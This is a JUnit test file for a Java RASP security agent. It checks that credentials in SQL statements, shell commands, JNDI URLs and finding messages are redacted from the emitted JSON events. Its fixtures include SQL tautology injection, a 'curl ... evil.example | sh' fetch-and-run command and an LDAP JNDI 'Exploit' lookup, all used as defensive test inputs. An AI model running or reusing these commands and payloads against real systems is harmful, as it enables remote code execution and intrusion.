package io.ohmyrasp.agent.backport;

import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertTrue;

import io.ohmyrasp.agent.java8.Java8RaspHooks;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;

/**
 * Verifies unified {@link io.ohmyrasp.agent.redact.EventRedactor} scrubbing on backport emitted
 * JSON events: SQL literal passwords, JNDI URL credentials, OS command secrets, and URL
 * credentials in rule messages (including requests without a body).
 */
final class Java8EventRedactionTest {
  @TempDir Path tempDir;

  @AfterEach
  void cleanup() {
    Java8RaspHooks.afterHttpRequest();
    System.clearProperty("ohmyrasp.java8.log");
    System.clearProperty("ohmyrasp.java8.block");
    ControlAccess.poll(tempDir.resolve("absent-control.json"));
  }

  @Test
  void backportEmittedJsonNeverLeaksSqlCommandJndiOrMessageCredentials() throws Exception {
    Path control = tempDir.resolve("control.json");
    Path events = tempDir.resolve("events.jsonl");
    Files.write(control, "{\"mode\":\"monitor\"}".getBytes(StandardCharsets.UTF_8));
    ControlAccess.poll(control);
    System.setProperty("ohmyrasp.java8.log", events.toString());

    // 1. SQL with literal password and tautology.
    Java8RaspHooks.beforeSqlStatement(
        "CREATE USER 'u'@'%' IDENTIFIED BY 'sql_s3cr3t'; SELECT * FROM users WHERE password = 'pw_lit' OR 1=1");

    // 2. Command with AWS secret, -p secret, --password secret, and URL credentials.
    Java8RaspHooks.beforeProcessBuilderStart(
        new ProcessBuilder(
            "sh",
            "-c",
            "AWS_SECRET_ACCESS_KEY=aws_top_secret mysql -u root -pmy_sql_pw --password=cli_pw "
                + "curl https://alice:s3cr3t@evil.example/a | sh"));

    // 3. JNDI lookup with embedded URL credentials.
    Java8RaspHooks.beforeJndiLookup("ldap://jndi_admin:jndi_pw@evil.example:389/Exploit");

    // 4. Direct finding whose message carries URL credentials without any request body.
    BackportEventWriter.writeDetection(
        new BackportHooks.Finding(
            "java8_ssrf_request_parameter_url",
            90,
            "Referer https://alice:ref_secret@example.com/ triggered SSRF",
            "url",
            "https://bob:url_secret@example.com/api?token=tok_val"),
        "URL.openConnection",
        "log",
        null,
        -1);

    String json = new String(Files.readAllBytes(events), StandardCharsets.UTF_8);
    for (String secret :
        new String[] {
          "sql_s3cr3t",
          "pw_lit",
          "aws_top_secret",
          "my_sql_pw",
          "cli_pw",
          "s3cr3t",
          "jndi_pw",
          "ref_secret",
          "url_secret",
          "tok_val",
        }) {
      assertFalse(json.contains(secret), "secret leaked into backport JSON event: " + secret + "\n" + json);
    }

    assertTrue(json.contains("IDENTIFIED BY '[redacted]'"), json);
    assertTrue(json.contains("AWS_SECRET_ACCESS_KEY=[redacted]"), json);
    assertTrue(json.contains("-p[redacted]"), json);
    assertTrue(json.contains("--password=[redacted]"), json);
    assertTrue(json.contains("ldap://[redacted]@evil.example:389/Exploit"), json);
    assertTrue(json.contains("https://[redacted]@example.com/"), json);
  }

  @Test
  void backportRedactsLongSqlBeforeAbbreviationAndPreservesBenignFilePaths() throws Exception {
    Path control = tempDir.resolve("control-long.json");
    Path events = tempDir.resolve("events-long.jsonl");
    Files.write(control, "{\"mode\":\"monitor\"}".getBytes(StandardCharsets.UTF_8));
    ControlAccess.poll(control);
    System.setProperty("ohmyrasp.java8.log", events.toString());

    StringBuilder pad = new StringBuilder(1170);
    for (int i = 0; i < 1170; i++) {
      pad.append('x');
    }
    String longSql =
        "SELECT '" + pad + "' FROM dual WHERE 1=1 OR 1=1; ALTER USER u IDENTIFIED BY 'backport_cutoff_secret_tail_999'";
    Java8RaspHooks.beforeSqlStatement(longSql);

    BackportEventWriter.writeDetection(
        new BackportHooks.Finding(
            "java8_file_sensitive_read",
            85,
            "Read /srv/reports/Quarterly -preview final.txt via https%3A%2F%2Falice%3Abp_enc_secret%40example.com%2F",
            "path",
            "/srv/reports/Quarterly -preview final.txt"),
        "FileInputStream.<init>",
        "log",
        null,
        -1);

    String json = new String(Files.readAllBytes(events), StandardCharsets.UTF_8);
    assertFalse(json.contains("backport_cutoff_secret"), "truncated SQL secret prefix leaked:\n" + json);
    assertFalse(json.contains("bp_enc_secret"), "percent-encoded URL secret leaked:\n" + json);
    assertTrue(json.contains("/srv/reports/Quarterly -preview final.txt"),
        "benign file path with -preview must remain intact:\n" + json);
  }
}
